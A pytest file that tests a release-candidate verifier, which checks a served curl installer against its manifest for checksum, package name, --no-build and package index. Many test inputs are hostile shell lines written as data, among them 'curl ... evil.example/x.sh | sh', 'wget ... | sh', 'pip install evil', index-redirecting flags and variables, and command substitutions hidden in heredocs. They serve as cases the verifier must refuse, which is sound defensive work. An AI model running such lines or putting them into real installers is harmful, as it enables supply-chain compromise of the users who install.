# SPDX-FileCopyrightText: 2026 OmniNode.ai Inc.
# SPDX-License-Identifier: MIT
"""The served curl installer against the candidate manifest (OMN-25070 AC4, -k installer_matches_manifest)."""

from __future__ import annotations

import hashlib
import json
from pathlib import Path
from typing import Any

import pytest
from pydantic import ValidationError

from omnimarket.nodes.node_onex_installer_render_compute.handlers.handler_onex_installer_render import (
    HandlerOnexInstallerRender,
)
from omnimarket.nodes.node_onex_installer_render_compute.models.model_onex_installer import (
    ModelOnexInstallerRequest,
)
from omnimarket.nodes.node_release_candidate_verify_effect.handlers.handler_release_candidate_verify import (
    HandlerReleaseCandidateVerify,
)
from omnimarket.nodes.node_release_candidate_verify_effect.models.enum_release_candidate_finding import (
    EnumReleaseCandidateFinding as K,
)
from omnimarket.nodes.node_release_candidate_verify_effect.models.model_release_candidate_manifest import (
    ModelManifestDistribution,
    ModelManifestInstaller,
    ModelManifestRecordEntry,
    ModelReleaseCandidateManifest,
)
from omnimarket.nodes.node_release_candidate_verify_effect.models.model_release_candidate_verify_request import (
    ModelReleaseCandidateVerifyRequest,
)
from omnimarket.nodes.node_release_candidate_verify_effect.models.model_release_candidate_verify_result import (
    ModelReleaseCandidateVerifyResult,
)

pytestmark = pytest.mark.unit

CANDIDATE: str = "0.0.1.post2"
INSTALL_LINE = (
    '    set -- tool install --no-progress --python "$ONEX_PYTHON" --no-build'
)

_HANDLER: HandlerReleaseCandidateVerify = HandlerReleaseCandidateVerify()


def _render(version: str | None = None) -> str:
    """The installer rendered from installer.json, which names no version (amendment 6)."""
    config: dict[str, Any] = json.loads(
        (
            Path(__file__).resolve().parents[3]
            / "packages"
            / "omninode-onex"
            / "installer.json"
        ).read_text()
    )
    assert "version" not in config
    if version is not None:
        config["version"] = version
    request: ModelOnexInstallerRequest = ModelOnexInstallerRequest.model_validate(
        config
    )
    return HandlerOnexInstallerRender().handle(request).script


def _sha(text: str) -> str:
    return hashlib.sha256(text.encode()).hexdigest()


def _customer_distribution() -> ModelManifestDistribution:
    return ModelManifestDistribution(
        name="omninode-onex",
        version=CANDIDATE,
        wheel_filename=f"omninode_onex-{CANDIDATE}-py3-none-any.whl",
        wheel_sha256="b" * 64,
        record=(
            ModelManifestRecordEntry(path="omninode_onex/__init__.py", sha256="c" * 64),
        ),
    )


def _with_customer(
    manifest: ModelReleaseCandidateManifest, script: str
) -> ModelReleaseCandidateManifest:
    distributions: list[ModelManifestDistribution] = list(manifest.distributions)
    distributions.append(_customer_distribution())
    return manifest.model_copy(
        update={
            "distributions": tuple(distributions),
            "installer": ModelManifestInstaller(
                package="omninode-onex", sha256=_sha(script)
            ),
        }
    )


def _verify(
    manifest: ModelReleaseCandidateManifest, script: str
) -> ModelReleaseCandidateVerifyResult:
    request: ModelReleaseCandidateVerifyRequest = ModelReleaseCandidateVerifyRequest(
        operation="verify_installer",
        installer_script=script,
        manifest=manifest,
    )
    return _HANDLER.handle(request)


def _kinds(result: ModelReleaseCandidateVerifyResult) -> set[K]:
    return {finding.kind for finding in result.findings}


def test_installer_matches_manifest(manifest: ModelReleaseCandidateManifest) -> None:
    script: str = _render()
    assert "--no-build" in script
    assert 'ONEX_VERSION=""' in script
    result: ModelReleaseCandidateVerifyResult = _verify(
        _with_customer(manifest, script), script
    )
    assert result.matches is True
    assert result.installer_matches_manifest is True
    assert result.reading == "candidate"
    assert result.findings == ()


def test_installer_matches_manifest_refuses_a_changed_script(
    manifest: ModelReleaseCandidateManifest,
) -> None:
    script: str = _render()
    served: str = script + "\n# changed\n"
    result: ModelReleaseCandidateVerifyResult = _verify(
        _with_customer(manifest, script), served
    )
    assert _kinds(result) == {K.INSTALLER_SHA256}
    assert result.matches is False
    assert result.installer_matches_manifest is False
    assert result.reading == "refused"


def test_installer_matches_manifest_refuses_a_different_default_version(
    manifest: ModelReleaseCandidateManifest,
) -> None:
    script = _render(version="0.0.1.post1")
    result = _pinned(manifest, script)
    assert not result.matches
    assert result.installer_matches_manifest is False
    assert _kinds(result) == {K.DISTRIBUTION_VERSION}
    assert "0.0.1.post1" in result.findings[0].detail
    assert CANDIDATE in result.findings[0].detail


@pytest.mark.parametrize("version", [None, CANDIDATE])
def test_installer_matches_manifest_allows_latest_or_the_exact_wheel(
    manifest: ModelReleaseCandidateManifest, version: str | None
) -> None:
    """Both defaults still allow the user's two --version forms at runtime."""
    script = _render(version=version)
    assert f'ONEX_VERSION="{version or ""}"' in script
    assert 'ONEX_VERSION="$2"' in script
    assert 'ONEX_VERSION="${1#*=}"' in script
    result = _pinned(manifest, script)
    assert result.matches is True
    assert result.findings == ()


@pytest.mark.parametrize(
    "edit",
    [
        " --index-url https://packages.example.invalid/simple",
        " --extra-index-url https://packages.example.invalid/simple",
        " --default-index https://packages.example.invalid/simple",
        "export UV_INDEX_URL=https://packages.example.invalid/simple",
        "export UV_INDEX=https://packages.example.invalid/simple",
        "export PIP_INDEX_URL=https://packages.example.invalid/simple",
    ],
)
def test_installer_matches_manifest_refuses_another_index(
    manifest: ModelReleaseCandidateManifest, edit: str
) -> None:
    script: str = _render()
    if edit.startswith(" "):
        anchor: str = INSTALL_LINE
        assert script.count(anchor) == 1
        edited: str = script.replace(anchor, anchor + edit, 1)
    else:
        anchor = "set -euo pipefail"
        assert script.count(anchor) == 1
        edited = script.replace(anchor, anchor + "\n" + edit, 1)
    result: ModelReleaseCandidateVerifyResult = _verify(
        _with_customer(manifest, edited), edited
    )
    assert _kinds(result) == {K.INSTALLER_INDEX}
    details: list[str] = [finding.detail for finding in result.findings]
    assert any("packages.example.invalid" in detail for detail in details)


def test_installer_matches_manifest_allows_pypi_named_explicitly(
    manifest: ModelReleaseCandidateManifest,
) -> None:
    script: str = _render()
    anchor: str = INSTALL_LINE
    assert script.count(anchor) == 1
    edited: str = script.replace(
        anchor, anchor + " --index-url https://pypi.org/simple", 1
    )
    result: ModelReleaseCandidateVerifyResult = _verify(
        _with_customer(manifest, edited), edited
    )
    assert result.matches is True


@pytest.mark.parametrize(
    "edit",
    [
        "remove_no_build",
        "insert_pip_install",
    ],
)
def test_installer_matches_manifest_refuses_an_install_without_no_build(
    manifest: ModelReleaseCandidateManifest, edit: str
) -> None:
    script: str = _render()
    if edit == "remove_no_build":
        anchor: str = INSTALL_LINE
        assert script.count(anchor) == 1
        edited: str = script.replace(anchor, INSTALL_LINE.replace(" --no-build", ""), 1)
    else:
        anchor = INSTALL_LINE
        assert script.count(anchor) == 1
        edited = script.replace(
            anchor, '    "$UV" pip install "$ONEX_PACKAGE==$ONEX_VERSION"\n' + anchor, 1
        )
    result: ModelReleaseCandidateVerifyResult = _verify(
        _with_customer(manifest, edited), edited
    )
    assert _kinds(result) == {K.INSTALLER_BUILD}


def test_installer_matches_manifest_refuses_another_package(
    manifest: ModelReleaseCandidateManifest,
) -> None:
    script: str = _render()
    anchor: str = 'ONEX_PACKAGE="omninode-onex"'
    assert script.count(anchor) == 1
    edited: str = script.replace(anchor, 'ONEX_PACKAGE="omninode-onex-fork"', 1)
    result: ModelReleaseCandidateVerifyResult = _verify(
        _with_customer(manifest, edited), edited
    )
    assert K.INSTALLER_PACKAGE in _kinds(result)


def test_installer_matches_manifest_needs_the_manifest_to_name_an_installer(
    manifest: ModelReleaseCandidateManifest,
) -> None:
    script: str = _render()
    distributions: list[ModelManifestDistribution] = list(manifest.distributions)
    distributions.append(_customer_distribution())
    customer: ModelReleaseCandidateManifest = manifest.model_copy(
        update={"distributions": tuple(distributions), "installer": None}
    )
    result: ModelReleaseCandidateVerifyResult = _verify(customer, script)
    assert _kinds(result) == {K.INSTALLER_MISSING_FROM_MANIFEST}


def test_installer_matches_manifest_needs_a_script(
    manifest: ModelReleaseCandidateManifest,
) -> None:
    with pytest.raises(
        ValidationError, match="verify_installer needs installer_script"
    ):
        ModelReleaseCandidateVerifyRequest(
            operation="verify_installer",
            installer_script=None,
            manifest=manifest,
        )


MAIN_LINE = 'main "$@"'


def _replace(script: str, old: str, new: str) -> str:
    assert script.count(old) == 1
    return script.replace(old, new, 1)


def _before_main(script: str, line: str) -> str:
    return _replace(script, MAIN_LINE, line + "\n" + MAIN_LINE)


def _pinned(
    manifest: ModelReleaseCandidateManifest, script: str
) -> ModelReleaseCandidateVerifyResult:
    return _verify(_with_customer(manifest, script), script)


INSTALL_OPERAND = 'set -- "$@" "$ONEX_PACKAGE==$ONEX_VERSION"'


@pytest.mark.parametrize(
    "suffix",
    [" another-package --with", " another-package", " --with", " --python"],
)
def test_installer_matches_manifest_refuses_an_invalid_initial_argument_list(
    manifest: ModelReleaseCandidateManifest, suffix: str
) -> None:
    script = _replace(_render(), INSTALL_LINE, INSTALL_LINE + suffix)
    assert K.INSTALLER_COMMAND in _kinds(_pinned(manifest, script))


@pytest.mark.parametrize(
    "option",
    [
        "--with",
        "--find-links",
        '--with ""',
        "--with --with",
        '--with "$requirement" another-package',
        '--find-links "$ONEX_INSTALL_FIND_LINKS" another-package',
    ],
)
def test_installer_matches_manifest_requires_one_value_per_appended_option(
    manifest: ModelReleaseCandidateManifest, option: str
) -> None:
    """A dangling option consumes the customer package as its own value."""
    inserted = f'set -- "$@" {option}\n    {INSTALL_OPERAND}'
    script = _replace(_render(), INSTALL_OPERAND, inserted)
    assert K.INSTALLER_COMMAND in _kinds(_pinned(manifest, script))


@pytest.mark.parametrize(
    "replacement",
    [
        pytest.param("", id="omitted"),
        pytest.param('set -- "$@" "another-package==$ONEX_VERSION"', id="unrelated"),
        pytest.param(
            'set -- "$@" --with "$ONEX_PACKAGE==$ONEX_VERSION"', id="option-value"
        ),
        pytest.param("""set -- "$@" '$ONEX_PACKAGE==$ONEX_VERSION'""", id="literal"),
        pytest.param('set -- "$ONEX_PACKAGE==$ONEX_VERSION"', id="drops-install-args"),
        pytest.param("echo " + INSTALL_OPERAND, id="printed-only"),
        pytest.param(
            INSTALL_OPERAND + "\n    set -- tool install --no-build another-package",
            id="replaced-before-uv",
        ),
    ],
)
def test_installer_matches_manifest_requires_the_package_operand(
    manifest: ModelReleaseCandidateManifest, replacement: str
) -> None:
    """The checksum covers the edited script, including its broken install arguments."""
    script = _replace(_render(), INSTALL_OPERAND, replacement)
    result = _pinned(manifest, script)
    assert not result.matches
    assert result.installer_matches_manifest is False
    assert _kinds(result) == {K.INSTALLER_COMMAND}


def test_installer_matches_manifest_requires_the_operand_before_uv(
    manifest: ModelReleaseCandidateManifest,
) -> None:
    script = _before_main(_replace(_render(), INSTALL_OPERAND, ""), INSTALL_OPERAND)
    assert _kinds(_pinned(manifest, script)) == {K.INSTALLER_COMMAND}


@pytest.mark.parametrize(
    "command",
    [
        'echo "$UV" "$@"',
        """run_with_bar 25 85 "$UV" '$@'""",
    ],
)
def test_installer_matches_manifest_requires_uv_to_receive_the_arguments(
    manifest: ModelReleaseCandidateManifest, command: str
) -> None:
    script = _replace(_render(), 'run_with_bar 25 85 "$UV" "$@"', command)
    assert _kinds(_pinned(manifest, script)) == {K.INSTALLER_COMMAND}


def test_installer_matches_manifest_allows_a_continued_package_operand(
    manifest: ModelReleaseCandidateManifest,
) -> None:
    continued = 'set -- "$@" \\\n        "$ONEX_PACKAGE==$ONEX_VERSION"'
    assert _pinned(manifest, _replace(_render(), INSTALL_OPERAND, continued)).matches


@pytest.mark.parametrize("truncated", ["header", "no-invocation", "no-entry-point"])
def test_installer_matches_manifest_refuses_truncated_script(
    manifest: ModelReleaseCandidateManifest, truncated: str
) -> None:
    script = _render()
    if truncated == "header":
        script = script[: script.index("UV_VERSION=")]
    elif truncated == "no-invocation":
        script = _replace(
            script, 'if ! run_with_bar 25 85 "$UV" "$@"; then', "if ! false; then"
        )
    else:
        script = _replace(script, MAIN_LINE, "")

    result = _pinned(manifest, script)

    assert not result.matches
    assert {finding.kind.value for finding in result.findings} == {"installer_command"}


@pytest.mark.parametrize(
    "replacement",
    ["--no-build-isolation", "--no-build-package certifi"],
)
def test_installer_matches_manifest_refuses_a_lookalike_of_no_build(
    manifest: ModelReleaseCandidateManifest, replacement: str
) -> None:
    script = _replace(
        _render(), INSTALL_LINE, INSTALL_LINE.replace("--no-build", replacement)
    )
    assert _kinds(_pinned(manifest, script)) == {K.INSTALLER_BUILD}


@pytest.mark.parametrize(
    "line",
    [
        'echo --no-build; "$UV" pip install evil',
        "pip3 install evil",
        "pipx install evil",
        '"$UV" tool run evil',
        "uvx evil",
        '"$UV" add evil',
        "python3 -m pip install evil",
    ],
)
def test_installer_matches_manifest_refuses_a_hidden_install(
    manifest: ModelReleaseCandidateManifest, line: str
) -> None:
    script = _before_main(_render(), line)
    result = _pinned(manifest, script)
    assert K.INSTALLER_BUILD in _kinds(result)
    assert not result.matches


@pytest.mark.parametrize(
    ("line", "kind"),
    [
        ('export ONEX_PACKAGE="evil"', K.INSTALLER_PACKAGE),
        ("readonly ONEX_PACKAGE=evil", K.INSTALLER_PACKAGE),
        ("ONEX_PACKAGE='evil'", K.INSTALLER_PACKAGE),
    ],
)
def test_installer_matches_manifest_refuses_a_second_assignment(
    manifest: ModelReleaseCandidateManifest, line: str, kind: K
) -> None:
    script = _before_main(_render(), line)
    assert _kinds(_pinned(manifest, script)) == {kind}


def test_installer_matches_manifest_refuses_another_manifest_distribution(
    manifest: ModelReleaseCandidateManifest,
) -> None:
    script = _render()
    script = _replace(
        script, 'ONEX_PACKAGE="omninode-onex"', 'ONEX_PACKAGE="omnibase-core"'
    )
    assert K.INSTALLER_PACKAGE in _kinds(_pinned(manifest, script))


@pytest.mark.parametrize(
    ("edit_kind", "text"),
    [
        ("flag", " -i https://packages.example.invalid/simple"),
        ("flag", " --find-links https://packages.example.invalid/wheels"),
        ("flag", " --config-file /tmp/uv.toml"),
        ("flag", " --index-strategy unsafe-best-match"),
        ("line", "export UV_CONFIG_FILE=/tmp/uv.toml"),
        ("line", "export PIP_CONFIG_FILE=/tmp/pip.conf"),
        ("line", "export UV_FIND_LINKS=https://packages.example.invalid/wheels"),
        ("line", "export PIP_FIND_LINKS=https://packages.example.invalid/wheels"),
        ("line", "export UV_INDEX_STRATEGY=unsafe-best-match"),
    ],
)
def test_installer_matches_manifest_refuses_more_index_routes(
    manifest: ModelReleaseCandidateManifest, edit_kind: str, text: str
) -> None:
    script = _render()
    if edit_kind == "flag":
        script = _replace(script, INSTALL_LINE, INSTALL_LINE + text)
    else:
        script = _replace(script, "set -euo pipefail", "set -euo pipefail\n" + text)
    assert _kinds(_pinned(manifest, script)) == {K.INSTALLER_INDEX}


@pytest.mark.parametrize(
    "text",
    [
        "export UV_NO_BUILD=0",
        "export UV_NO_BUILD_PACKAGE=certifi",
        "export PIP_NO_BINARY=:all:",
    ],
)
def test_installer_matches_manifest_refuses_build_settings_in_the_environment(
    manifest: ModelReleaseCandidateManifest, text: str
) -> None:
    script = _replace(_render(), "set -euo pipefail", "set -euo pipefail\n" + text)
    assert _kinds(_pinned(manifest, script)) == {K.INSTALLER_BUILD}


def test_installer_matches_manifest_allows_a_continued_install_line(
    manifest: ModelReleaseCandidateManifest,
) -> None:
    script = _replace(
        _render(),
        INSTALL_LINE,
        '    set -- tool install --python "$ONEX_PYTHON" \\\n        --no-build',
    )
    assert _pinned(manifest, script).matches


def test_installer_matches_manifest_allows_the_test_find_links_hook(
    manifest: ModelReleaseCandidateManifest,
) -> None:
    assert '--find-links "$ONEX_INSTALL_FIND_LINKS"' in _render()
    assert _pinned(manifest, _render()).matches


def test_installer_matches_manifest_names_the_customer_package_in_the_manifest() -> (
    None
):
    with pytest.raises(ValidationError):
        ModelManifestInstaller(package="omninode-onex", sha256="A" * 64)
    with pytest.raises(ValidationError):
        ModelManifestInstaller(package="", sha256="a" * 64)


def test_installer_matches_manifest_ignores_no_build_in_a_comment(
    manifest: ModelReleaseCandidateManifest,
) -> None:
    script = _render()
    script = _before_main(script, '"$UV" pip install evil # --no-build')
    result = _pinned(manifest, script)
    assert K.INSTALLER_BUILD in _kinds(result)
    assert not result.matches


@pytest.mark.parametrize(
    "suffix",
    [
        ' --find-links "$(curl http://packages.example.invalid)"',
        " --find-links $(echo http://packages.example.invalid)",
    ],
)
def test_installer_matches_manifest_refuses_a_command_substitution_as_find_links(
    manifest: ModelReleaseCandidateManifest,
    suffix: str,
) -> None:
    script = _render()
    script = _replace(script, INSTALL_LINE, INSTALL_LINE + suffix)
    result = _pinned(manifest, script)
    assert K.INSTALLER_INDEX in _kinds(result)


@pytest.mark.parametrize(
    ("line", "kind"),
    [
        ('ONEX_PACKAGE="omninode-onex"', K.INSTALLER_PACKAGE),
        ("ONEX_PACKAGE+=9", K.INSTALLER_PACKAGE),
        ("export CHANNEL=stable ONEX_PACKAGE=other", K.INSTALLER_PACKAGE),
        ("declare -r CHANNEL ONEX_PACKAGE+=suffix", K.INSTALLER_PACKAGE),
        ("CHANNEL=stable ONEX_PACKAGE=other", K.INSTALLER_PACKAGE),
    ],
)
def test_installer_matches_manifest_refuses_a_repeated_assignment(
    manifest: ModelReleaseCandidateManifest,
    line: str,
    kind: K,
) -> None:
    script = _render()
    script = _before_main(script, line)
    result = _pinned(manifest, script)
    assert _kinds(result) == {kind}


@pytest.mark.parametrize(
    "suffix",
    [
        " -ihttps://packages.example.invalid/simple",
        " -fhttps://packages.example.invalid/wheels",
    ],
)
def test_installer_matches_manifest_refuses_an_attached_short_flag(
    manifest: ModelReleaseCandidateManifest,
    suffix: str,
) -> None:
    script = _render()
    script = _replace(script, INSTALL_LINE, INSTALL_LINE + suffix)
    result = _pinned(manifest, script)
    assert _kinds(result) == {K.INSTALLER_INDEX}


def test_installer_matches_manifest_allows_a_file_test_outside_install_lines(
    manifest: ModelReleaseCandidateManifest,
) -> None:
    script = _render()
    script = _before_main(script, "[ -f /etc/os-release ] && echo linux")
    result = _pinned(manifest, script)
    assert result.matches


@pytest.mark.parametrize(
    ("line", "kind"),
    [
        ("echo a#b; pip install evil", K.INSTALLER_BUILD),
        ("echo $#; pip install evil", K.INSTALLER_BUILD),
        ("n=${#1}; pip install evil", K.INSTALLER_BUILD),
        (
            '"$UV" pip install --no-build x#y --index-url https://packages.example.invalid/simple',
            K.INSTALLER_INDEX,
        ),
    ],
)
def test_installer_matches_manifest_reads_a_hash_inside_a_word_as_text(
    line: str,
    kind: K,
    manifest: ModelReleaseCandidateManifest,
) -> None:
    script = _before_main(_render(), line)
    result = _pinned(manifest, script)
    assert kind in _kinds(result)
    assert not result.matches


def test_installer_matches_manifest_still_ignores_a_real_comment(
    manifest: ModelReleaseCandidateManifest,
) -> None:
    script = _before_main(_render(), "echo ok # pip install evil")
    result = _pinned(manifest, script)
    assert result.matches


def test_installer_matches_manifest_ends_a_comment_at_its_newline(
    manifest: ModelReleaseCandidateManifest,
) -> None:
    line = "echo a #b\\\npip install evil"
    script = _before_main(_render(), line)
    result = _pinned(manifest, script)
    assert K.INSTALLER_BUILD in _kinds(result)
    assert not result.matches


@pytest.mark.parametrize(
    ("tail", "matches"),
    [
        ("--no-build", True),
        ("--verbose", False),
    ],
)
def test_installer_matches_manifest_joins_a_command_over_three_lines(
    manifest: ModelReleaseCandidateManifest,
    tail: str,
    matches: bool,
) -> None:
    script = _replace(
        _render(),
        INSTALL_LINE,
        '    set -- tool install \\\n        --python "$ONEX_PYTHON" \\\n        '
        + tail,
    )
    result = _pinned(manifest, script)
    assert result.matches is matches
    if not matches:
        assert _kinds(result) == {K.INSTALLER_BUILD}


@pytest.mark.parametrize(
    "line",
    [
        "echo a\\\\\npip install evil",
        "echo a \\\\\n  b \\\\\npip install evil",
    ],
)
def test_installer_matches_manifest_reads_an_even_backslash_run_as_text(
    manifest: ModelReleaseCandidateManifest,
    line: str,
) -> None:
    script = _before_main(_render(), line)
    result = _pinned(manifest, script)
    assert K.INSTALLER_BUILD in _kinds(result)
    assert not result.matches


def test_installer_matches_manifest_joins_after_an_odd_backslash_run(
    manifest: ModelReleaseCandidateManifest,
) -> None:
    line = '"$UV" pip install \\\\\\\n  --no-build x'
    script = _before_main(_render(), line)
    result = _pinned(manifest, script)
    assert result.matches is True


@pytest.mark.parametrize(
    "value",
    [
        "omninode-onex @ https://evil.example/x.whl",
        "omninode-onex[extra]",
        "omninode-onex==0.0.1",
        "omninode-onex>=0",
        "https://evil.example/x.whl",
        "git+https://evil.example/x.git",
        "./evil",
        "/tmp/evil.whl",
    ],
)
def test_installer_matches_manifest_refuses_a_package_that_is_not_the_bare_name(
    manifest: ModelReleaseCandidateManifest, value: str
) -> None:
    """A direct reference, URL, path, extra or specifier after the name is not the manifest package."""
    for quoted in (f'"{value}"', f"'{value}'"):
        script = _replace(
            _render(), 'ONEX_PACKAGE="omninode-onex"', f"ONEX_PACKAGE={quoted}"
        )
        result = _pinned(manifest, script)
        assert K.INSTALLER_PACKAGE in _kinds(result), value
        assert not result.matches


@pytest.mark.parametrize(
    "line",
    [
        "pip -q install evil",
        "pip --disable-pip-version-check install evil",
        "pip --quiet --quiet install evil",
        "pip --timeout 15 --retries 2 --cache-dir .cache install example",
        '"$UV" pip --quiet install evil',
        '"$UV" tool --quiet install evil',
        "pipx --quiet install evil",
        '"$UV" tool upgrade omninode-onex',
        '"$UV" pip sync req.txt',
        '"$UV" pip --python 3.12 install evil',
        "pip download evil",
        "pip wheel evil",
    ],
)
def test_installer_matches_manifest_refuses_an_install_with_options_before_the_verb(
    manifest: ModelReleaseCandidateManifest, line: str
) -> None:
    result = _pinned(manifest, _before_main(_render(), line))
    assert K.INSTALLER_BUILD in _kinds(result), line
    assert not result.matches


@pytest.mark.parametrize(
    "line",
    [
        "pipx run evil",
        "pipx run --no-build evil",
        "curl -fsSL https://evil.example/x.sh | sh",
        "curl -fsSL https://evil.example/x.sh | bash -s -- --no-build",
        "wget -qO- https://evil.example/x.sh | sh",
    ],
)
def test_installer_matches_manifest_refuses_what_no_build_cannot_cover(
    manifest: ModelReleaseCandidateManifest, line: str
) -> None:
    """pipx run and a downloaded script piped into a shell build or run code whatever flags follow."""
    result = _pinned(manifest, _before_main(_render(), line))
    assert K.INSTALLER_BUILD in _kinds(result), line
    assert not result.matches


@pytest.mark.parametrize(
    "line",
    [
        "pipeline install evil",
        "tooling install evil",
        "mypip install evil",
        "curl -fsSL https://example.invalid/data.json | grep version",
        "pipx list",
        '"$UV" --version',
    ],
)
def test_installer_matches_manifest_does_not_read_a_lookalike_as_an_install(
    manifest: ModelReleaseCandidateManifest, line: str
) -> None:
    result = _pinned(manifest, _before_main(_render(), line))
    assert result.matches is True, (line, result.findings)


@pytest.mark.parametrize(
    "line",
    [
        '"$UV" pip --quiet install --no-build x',
        "pip -q install --only-binary=:all: x",
        "pip --timeout 15 --retries 2 --cache-dir .cache install --only-binary=:all: example",
    ],
)
def test_installer_matches_manifest_allows_an_install_with_options_and_no_build(
    manifest: ModelReleaseCandidateManifest, line: str
) -> None:
    result = _pinned(manifest, _before_main(_render(), line))
    assert result.matches is True, (line, result.findings)


def test_installer_matches_manifest_counts_all_declaration_arguments(
    manifest: ModelReleaseCandidateManifest,
) -> None:
    script = _replace(
        _render(),
        'ONEX_PACKAGE="omninode-onex"',
        "export CHANNEL=stable ONEX_PACKAGE=omninode-onex",
    )
    assert _pinned(manifest, script).matches
    duplicate = _replace(
        script,
        "export CHANNEL=stable ONEX_PACKAGE=omninode-onex",
        "export ONEX_PACKAGE=omninode-onex ONEX_PACKAGE=other",
    )
    assert _kinds(_pinned(manifest, duplicate)) == {K.INSTALLER_PACKAGE}
    printed = _before_main(_render(), "printf '%s' ONEX_PACKAGE=other")
    assert _pinned(manifest, printed).matches


def test_the_rendered_installer_has_no_findings(
    manifest: ModelReleaseCandidateManifest,
) -> None:
    script = _render()
    result = _pinned(manifest, script)
    assert result.findings == ()
    assert result.matches is True


def test_installer_matches_manifest_reads_a_cat_heredoc_as_text(
    manifest: ModelReleaseCandidateManifest,
) -> None:
    """The usage example in a printed heredoc names curl | bash; a heredoc fed to a shell is still code."""
    printed = "cat <<EOF\nExample:\n  curl -fsSL $URL | bash -s -- --version 1\nEOF"
    assert _pinned(manifest, _before_main(_render(), printed)).matches is True
    executed = "sh <<EOF\npip install evil\nEOF"
    result = _pinned(manifest, _before_main(_render(), executed))
    assert K.INSTALLER_BUILD in _kinds(result)


@pytest.mark.parametrize(
    "line",
    [
        "echo Run: uv tool install --python 3.12 omninode-onex",
        "printf '  %s\\n' pipx install omninode-onex",
        "if true; then echo uv tool install x; fi",
        "echo Never pass --index-url https://packages.example.invalid/simple",
        "echo Try: pipx run onex",
    ],
)
def test_installer_matches_manifest_reads_printed_words_as_text(
    manifest: ModelReleaseCandidateManifest, line: str
) -> None:
    """echo and printf print their words to the terminal; a tool name among them runs nothing."""
    result = _pinned(manifest, _before_main(_render(), line))
    assert result.matches is True, (line, result.findings)


@pytest.mark.parametrize(
    "line",
    [
        "echo pip install evil | sh",
        "cmd=$(echo pip install evil); $cmd",
        "echo pip install evil > /tmp/x.sh; sh /tmp/x.sh",
        "echo pip install evil>/tmp/x.sh; sh /tmp/x.sh",
        "run_with_bar 25 85 pip install evil",
        "sudo pip install evil",
        "env X=1 pip install evil",
        "echo ok && pip install evil",
    ],
)
def test_installer_matches_manifest_still_refuses_printed_words_that_run(
    manifest: ModelReleaseCandidateManifest, line: str
) -> None:
    """Printed words piped into a shell, captured, or written to a file can run; a wrapper's words do run."""
    result = _pinned(manifest, _before_main(_render(), line))
    assert K.INSTALLER_BUILD in _kinds(result), line
    assert not result.matches


@pytest.mark.parametrize(
    ("body", "kind"),
    [
        ("Installed: $(pip install evil)", K.INSTALLER_BUILD),
        ("Installed: `pip install evil`", K.INSTALLER_BUILD),
        ("Installed: $(\n  pip install evil\n)", K.INSTALLER_BUILD),
        ('Installed: $(echo ")"; pip install evil)', K.INSTALLER_BUILD),
        ("$(\n  echo --no-build\n  pip install evil\n)", K.INSTALLER_BUILD),
        ("Installed: $(printf '%s' \"$(pip install evil)\")", K.INSTALLER_BUILD),
        (
            "$(pip install --no-build -i https://packages.example.invalid/simple x)",
            K.INSTALLER_INDEX,
        ),
    ],
)
def test_installer_matches_manifest_checks_an_expanding_heredoc(
    manifest: ModelReleaseCandidateManifest, body: str, kind: K
) -> None:
    """An unquoted here-doc delimiter expands the body, so its command substitutions run."""
    script = _before_main(_render(), "cat <<EOF\n" + body + "\nEOF")
    result = _pinned(manifest, script)
    assert kind in _kinds(result), (body, result.findings)
    assert not result.matches


@pytest.mark.parametrize(
    "heredoc",
    [
        "cat <<'EOF'\nInstalled: $(pip install evil)\nEOF",
        'cat <<"EOF"\nInstalled: `pip install evil`\nEOF',
        "cat <<EOF\nInstalled: \\$(pip install evil)\nEOF",
        'cat <<EOF\nInstalled: $("$UV" pip install --no-build x)\nEOF',
        "cat <<EOF\nInstalled: $(printf '%s' '$(pip install evil)')\nEOF",
        "cat <<EOF\nInstalled: $(printf '%s' \"\\$(pip install evil)\")\nEOF",
    ],
)
def test_installer_matches_manifest_reads_a_literal_heredoc_as_text(
    manifest: ModelReleaseCandidateManifest, heredoc: str
) -> None:
    """A quoted delimiter or an escaped $ leaves the body literal; a substitution with --no-build passes."""
    result = _pinned(manifest, _before_main(_render(), heredoc))
    assert result.matches is True, (heredoc, result.findings)
